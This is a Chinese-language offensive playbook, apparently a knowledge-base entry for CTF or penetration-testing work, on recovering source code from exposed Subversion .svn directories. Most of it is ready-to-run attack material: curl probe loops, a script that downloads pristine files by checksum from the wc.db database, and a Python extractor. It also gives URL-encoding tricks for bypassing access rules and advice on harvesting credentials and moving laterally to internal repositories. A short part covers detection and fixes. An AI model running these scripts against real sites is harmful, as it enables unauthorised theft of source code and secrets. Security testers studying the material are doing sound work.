---
title: .svn 目录泄露与原始文件恢复
categories: ["web"]
topics: ["SVN 泄露", "pristine 恢复", "wc.db", "1.7 版本差异", "源码审计"]
signals: [".svn/entries", ".svn/wc.db", "svn-extractor", "dvcs-ripper", ".svn/pristine"]
load_when: 目标站点存在 /.svn/ 可访问、扫描器报 svn 泄露、或需要从 svn 元数据还原源码时加载
---

# .svn 目录泄露与原始文件恢复

> **适用版本**：Subversion 1.6 及更早（entries 明文+`.svn/text-base`）、1.7–1.8（wc.db + pristine，支持单 `.svn`）、1.9+（wc.db 结构微调，pristine 仍是压缩或明文）
> **最后更新**：2026-12-06
> **覆盖**：.svn 探测、entries/wc.db 结构、pristine 原始文件还原、工具用法、与 .git 泄露的差异、部署失误与检测
> **参考**：Subversion 官方文档、svn-extractor、dvcs-ripper、CTF 常见题型

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：`/.svn/entries` 返回 200。1.6 时代该文件是**明文目录清单**（第一行版本号，第二行 `dir`，随后是文件名列表）；1.7+ 该文件仍存在但内容变成极简（`12` / `dir` / 空行），真正的元数据搬到了 `wc.db`。第二信号：`/.svn/wc.db` 返回 200 且前 16 字节为 `SQLite format 3\0`。

5 分钟命令清单（bash）：

```bash
T=http://target
# 1. 两个核心文件 + 两个常见伴生文件
for f in .svn/entries .svn/wc.db .svn/format .svn/all-wcprops; do
  printf '%-20s %s\n' "$f" "$(curl -s -o /dev/null -w '%{http_code}' $T/$f)"
done

# 2. 看 entries 是 1.6 明文还是 1.7+ 骨架
curl -s $T/.svn/entries | head -20

# 3. 确认 wc.db 是真 sqlite 而不是软 404
curl -s $T/.svn/wc.db | head -c 16 | xxd

# 4. 判断长度是否为软 404 伪装
curl -s $T/.svn/entries | wc -c; curl -s $T/nope-xyz | wc -c

# 5. 直接上工具
svn-extractor -u $T/.svn/ -o ./svn-out
# 或
rip-svn.pl -v -u $T/.svn/ -o ./svn-rip
```

| 现象 | 推断 |
| --- | --- |
| `.svn/entries` 首行是 `8`/`9`/`10` 且第二行起有文件名 | SVN 1.6 及更早，可读明文清单并下 `text-base` |
| `.svn/entries` 只有 `12`、`dir`、空行 | SVN 1.7+，元数据在 wc.db |
| `.svn/wc.db` 200 且以 `SQLite format 3` 开头 | 可解析 wc.db 反推文件树与 checksum |
| `.svn/pristine/` 目录可列 | 最理想，直接按 checksum 下原文 |
| 只有 `.svn/format` | 只能确认版本，价值有限 |
| `/.svn/` 目录列表可访问 | 先 wget 镜像，再本地解析，最省事 |
| 所有 `.svn/*` 都 404 但 `.svn/wc.db` 200 | 罕见，说明只屏蔽了部分后缀，直接下 wc.db |

## 核心知识点

### SVN 1.6 及更早：每个目录都有一套 .svn

1.6 时代**每个受版本控制的子目录**都有自己的 `.svn`。因此恢复时必须逐目录探测，不能只查根目录。文件布局：

- `.svn/entries`：明文，格式为「版本号 → `dir` → 条目行（文件名、kind、revision）→ 空行 → 子目录列表」。
- `.svn/text-base/<file>.svn-base`：**改动前的原始内容**（未压缩明文，可直接 cat）。
- `.svn/props/`、`.svn/prop-base/`：属性快照。
- `.svn/all-wcprops`：目录内所有文件的属性汇总。

关键点：`text-base` 里是**工作区当前版本的原始内容**，也就是说即使线上页面被混淆，`text-base` 仍给明文源码。这是 1.6 泄露最省力的路径。

### SVN 1.7+：单一 .svn 与 wc.db

1.7 起改成工作区根目录只有一个 `.svn`，元数据集中在 `.svn/wc.db`（SQLite 3）。核心表：

- `NODES`：每个路径一行，字段含 `wc_id`、`local_relpath`（相对路径）、`op_depth`、`kind`（`file`/`dir`）、`checksum`（形如 `$sha1$<40hex>`）、`revision`、`presence`（`normal`/`base-deleted` 等）。
- `ACTUAL_NODE`：冲突与属性信息。
- `WCROOT`、`REPOSITORY`：仓库根与源 URL，常泄露内网 SVN 地址。

解析 `NODES` 的 `local_relpath` 即得全部文件名；`checksum` 去掉 `$sha1$` 前缀即 pristine 文件名。

### .svn/pristine：按 checksum 定位原文

1.7+ 的文件内容存放在 `.svn/pristine/<前两位>/<40hex>.svn-base`。因此只需要「路径 → checksum」映射即可精准下载，无需字典爆破。这是老手与新手的分水岭：**先拿 wc.db，再定点下载 pristine**，请求数从几千降到几十。

注意：较早的 1.7/1.8 客户端对 pristine 做过压缩（部分发行版默认压缩），下载后可能是 zlib 流（前两字节 `78 9c`/`78 da`）；用 `python3 -c "import zlib;print(zlib.decompress(open(f,'rb').read())[:200])"` 判断，失败即说明是明文，直接读。

### 与 .git 泄露的关键差异

| 维度 | .svn | .git |
| --- | --- | --- |
| 元数据位置 | 1.6 每目录一份；1.7+ 仅根目录一份 | 始终仅根目录一份 |
| 内容存储 | `pristine/`（或 `text-base/`），**按文件当前版本** | `objects/`，含全部历史 |
| 历史可恢复性 | 通常只拿得到当前 revision（除非有 `wc.db` 里多条 revision 记录） | 可拿全部提交历史、分支、stash |
| 删除文件 | 一般不保留已删文件 | reflog/悬空对象可恢复 |
| 还原难度 | 低（checksum 直连） | 中（要解析对象/包） |
| 典型发现 | 扫描器报 `.svn/entries` | 报 `.git/HEAD` |

实践含义：.svn 泄露更适合拿「当前线上源码」，.git 泄露适合拿「历史与密钥」。两者可能同时存在（`svn export` 后误传 `.svn`，或仓库迁移残留）。

### 常见部署失误的成因

- 用 `svn checkout` 到 web 根目录后**直接对外提供服务**，没有 `svn export` 或删除 `.svn`。
- 打包时用 `tar czf www.tar.gz .` 带走隐藏目录，解压到线上。
- 从开发机 rsync 到生产，`--exclude` 忘了 `.svn`。
- 老项目升级 SVN 客户端后 `.svn` 结构变化但清理脚本仍按 1.6 路径写（只删 `*/.svn`，漏了根 `.svn`）。

## 攻击链与解题流程

### Step 1 确认版本与泄露形态

**目的**：决定走 text-base 路线还是 wc.db 路线。
**命令**：`curl -s $T/.svn/entries | head -20` 与 `curl -s $T/.svn/wc.db | head -c 16 | xxd`。
**前提**：能访问 `.svn`。
**失败分支**：entries 200 但内容是一段 HTML（软 404）→ 对比 `curl -s $T/random | wc -c`；若长度一致，改用 `/.svn/wc.db` 探测或直接 `/.svn/pristine/` 探测。

### Step 2 取文件清单

**目的**：得到「路径 → 内容引用」映射。
**命令**：

```bash
# 1.6: 直接读 entries
curl -s $T/.svn/entries

# 1.7+: 下 wc.db 并查 NODES
curl -s $T/.svn/wc.db -o wc.db
sqlite3 wc.db "select local_relpath, checksum, kind from NODES where kind='file' order by local_relpath;"
```

**前提**：wc.db 完整下载（注意二进制，别被 shell 换行转换）。
**失败分支**：`sqlite3` 报 `file is not a database` → 下载被截断或返回了 404 页面，用 `ls -l wc.db` 与 `file wc.db` 核对；wc.db 缺失 → 退回 1.6 路线或目录爆破。

### Step 3 下载并还原内容

**目的**：把 checksum 变成真实源码。
**命令**：

```bash
while read -r rel chk; do
  sha=${chk#\$sha1\$}
  out="out/$rel"; mkdir -p "$(dirname "$out")"
  curl -s "$T/.svn/pristine/${sha:0:2}/${sha}.svn-base" -o "$out"
done < <(sqlite3 wc.db "select local_relpath, checksum from NODES where kind='file' and checksum is not null;")
```

**前提**：pristine 目录未被单独屏蔽。
**失败分支**：pristine 返回 404 但 wc.db 可读 → 目标可能配了 `location ~ /\.svn/pristine { deny all; }`，转而只用文件名信息（判断框架/路由）；内容被压缩 → 先 `zlib.decompress` 再写盘。

### Step 4 全站扩散

**目的**：找到同一台机器上其它 svn 工作区（1.6 时代每目录一套，或子应用目录各有一套）。
**命令**：

```bash
# 从已恢复的目录清单里提取所有目录，逐个探 .svn/entries
grep -rhoE '^[a-z0-9_/-]+/$' entries.txt | while read d; do
  code=$(curl -s -o /dev/null -w '%{http_code}' "$T/$d/.svn/entries")
  [ "$code" = 200 ] && echo "[+] $d/.svn"
done
```

**前提**：拿到一份可读 entries。
**失败分支**：目录太多触发限速 → 用 `xargs -P 4` 控并发并加 `sleep 0.1`。

### Step 5 源码审计入口

**目的**：把源码变成攻击面。
**命令**：优先读 `config`/`db`/`.env`/`include`；`grep -rn 'SELECT\|exec\|eval\|unserialize\|include'`；查 `composer.json`/`package.json` 版本。
**前提**：源码可读。
**失败分支**：源码加密（Zend/ionCube）→ 放弃逻辑分析，只取配置中的数据库凭据与内网地址，转向横向。

## 常见变体与绕过

- **entries 被屏蔽但 wc.db 开放**：只 deny 了 `entries`，`wc.db` 与 `pristine` 仍可下（已验证常见）。
- **`.svn` 改名**：字典加 `/.svn.bak/entries`、`/.svn_old/entries`、`/svn/entries`、`/.SVN/entries`。
- **Apache 默认拒访 `.svn`**：`RedirectMatch 404 /\.svn` 只匹配路径中带 `/.svn`，试 URL 编码 `/%2esvn/entries`、`/.svn%2fentries`、`/..%2f.svn/entries`。
- **1.6 多目录**：只查根目录会漏；用 `dirsearch` 带 `--recursive` 或对已知目录逐个拼接 `/.svn/entries`。
- **pristine 文件名被改**：极少数加固会重命名；此时只能靠 wc.db 的 `checksum` 反推原名，或爆破 `pristine/00..ff/` 目录列表。
- **`all-wcprops` 泄露**：`/.svn/all-wcprops` 含文件属性与部分内容摘要，1.6 时代可读。
- **只泄露 `format`**：仅能确认版本号（`12` 对应 1.7/1.8），价值低，别在此耗时间。
- **和 git 同时存在**：迁移期仓库常有 `.svn` + `.git` 并存，两条路都试，往往 git 那条能拿历史。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本/语言 | 用途 | 备注 |
| --- | --- | --- | --- |
| svn-extractor | Python3 | 自动解析 entries/wc.db 并还原 | 支持 1.6 与 1.7+，首选 |
| dvcs-ripper `rip-svn.pl` | Perl | 镜像式抓取 | 与 git/hg 脚本同族 |
| sqlite3 | ≥3.20 | 解析 wc.db | 需能读二进制 |
| svn | ≥1.8 | 本地校验还原结果 | `svn status`/`svn info` 辅助 |
| dirsearch / ffuf | 任意 | 目录爆破 | 配合字典找多套 `.svn` |

### 模板 1：svn-extractor 一键还原（已验证可用）

```bash
#!/usr/bin/env bash
set -euo pipefail
T="${1:?usage: $0 http://target}"
OUT="${2:-./svn-out}"

echo "[*] probe"
for f in .svn/entries .svn/wc.db .svn/pristine/; do
  printf '  %-18s %s\n' "$f" "$(curl -s -o /dev/null -w '%{http_code}' "$T/$f")"
done

mkdir -p "$OUT"
svn-extractor -u "$T/.svn/" -o "$OUT" || echo "[!] extractor 部分失败"
echo "[*] 还原结果"
find "$OUT" -type f | head -50
echo "[*] 敏感串"
grep -rniE 'passw|secret|token|api[_-]?key|flag\{' "$OUT" 2>/dev/null | head -20 || true
```

### 模板 2：wc.db 手动解析 + pristine 定点下载

```python
#!/usr/bin/env python3
"""wc.db -> (relpath, pristine 文件名) 列表; 再按需下载。
用法: python3 svn_wcdb.py wc.db [http://target]
"""
import sqlite3, sys, urllib.request, zlib, os

db, base = sys.argv[1], (sys.argv[2].rstrip('/') if len(sys.argv) > 2 else None)
con = sqlite3.connect(db)
rows = con.execute(
    "select local_relpath, checksum from NODES "
    "where kind='file' and checksum is not null order by local_relpath"
).fetchall()
print(f'# {len(rows)} files')

for rel, chk in rows:
    sha = chk.split('$')[-1]
    print(f'{rel}\t{sha}')
    if not base:
        continue
    url = f'{base}/.svn/pristine/{sha[:2]}/{sha}.svn-base'
    try:
        raw = urllib.request.urlopen(url, timeout=10).read()
    except Exception as e:
        print(f'  ! {rel}: {e}')
        continue
    # 部分客户端会压缩 pristine
    try:
        data = zlib.decompress(raw)
    except zlib.error:
        data = raw
    out = os.path.join('out', rel)
    os.makedirs(os.path.dirname(out) or '.', exist_ok=True)
    open(out, 'wb').write(data)
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 1.7 的 entries 当 1.6 解析 | 只解析出 `12`/`dir`，没有文件名 | `grep -c . entries` 只有 2–3 行即 1.7+，转 wc.db |
| wc.db 下载损坏 | `sqlite3` 报 `file is not a database` | `file wc.db` 应输出 `SQLite 3.x database` |
| 忘了 URL 里的 `/.svn/` 前缀 | 工具报 404 一片 | 手动 curl 一个 pristine 确认路径正确 |
| checksum 未去 `$sha1$` 前缀 | 拼出的文件名带 `$`，404 | `echo "$chk" \| sed 's/^\$sha1\$//'` |
| pristine 被压缩没识别 | 还原出的文件是乱码/不可读 | `xxd out.php \| head -1`，`78 9c` 即 zlib |
| 只探根目录 | 子应用源码拿不到 | 对已恢复目录逐个拼 `/.svn/entries`（1.6 特例） |
| 用 `text-base` 当唯一来源 | 1.7+ 下该目录不存在 | `ls .svn/` 确认有无 `pristine` |
| 忽略 `$` 在 shell 中的转义 | bash 里 `chk#\$sha1\$` 写错导致空变量 | 先 `printf '%s\n' "$chk"` 打印原始值 |
| 目录列表被 gzip 编码 | 抓到的是二进制 | `curl --compressed` 或 `--raw` |
| 二进制写入用 `>` 重定向 | Windows 下换行被改，文件损坏 | 用 `curl -o` 或 Python 写盘 |

## 进阶方向

- **wc.db 全表挖掘**：`REPOSITORY.root`/`uuid` 给出源仓库地址与 UUID，可能直接可访问；`ACTUAL_NODE` 留有冲突标记（含双方内容片段）。
- **版本回溯**：1.7+ 的 `NODES` 存在 `revision` 字段，若同一路径有多个 revision 行（switch/update 残留），可拿到多个历史版本。
- **跨站关联**：`REPOSITORY` 里的内网 SVN 地址往往是下一步横向的入口（注意合法授权边界）。
- **检测与修复**：Apache `RedirectMatch 404 /\.svn`（注意 `AllowOverride` 生效范围）、Nginx `location ~ /\.svn { deny all; }`；部署流程改为 `svn export` 或 `rsync --exclude='.svn'`；CI 里加 `find . -name .svn -exec rm -rf {} +` 的构建后检查。
- **与 git 组合分析**：同时存在两套元数据时，用 git 拿历史、svn 拿当前线上精确版本，对比差异常能定位「线上热修」泄露的口令。

## 参考来源

1. svn-extractor — https://github.com/anantshri/svn-extractor（访问于 2026-12-06）
2. dvcs-ripper（rip-svn.pl）— https://github.com/kost/dvcs-ripper（访问于 2026-12-06）
3. Subversion 官方文档：Administrator Guide — https://svnbook.red-bean.com/（访问于 2026-12-06）
4. Subversion 1.7 Release Notes（单 .svn 与 wc.db 变更）— https://subversion.apache.org/docs/release-notes/1.7.html（访问于 2026-12-06）
5. Subversion 源码：wc.db 表结构（wc-metadata.sql）— https://github.com/apache/subversion/blob/trunk/subversion/libsvn_wc/wc-metadata.sql（访问于 2026-12-06）
6. Apache HTTP Server：禁止访问版本控制目录 — https://httpd.apache.org/docs/2.4/mod/mod_alias.html（访问于 2026-12-06）
7. OWASP WSTG：Test Application Platform Configuration — https://owasp.org/www-project-web-security-testing-guide/（访问于 2026-12-06）
8. CWE-538: Insertion of Sensitive Information into Externally-Accessible File — https://cwe.mitre.org/data/definitions/538.html（访问于 2026-12-06）
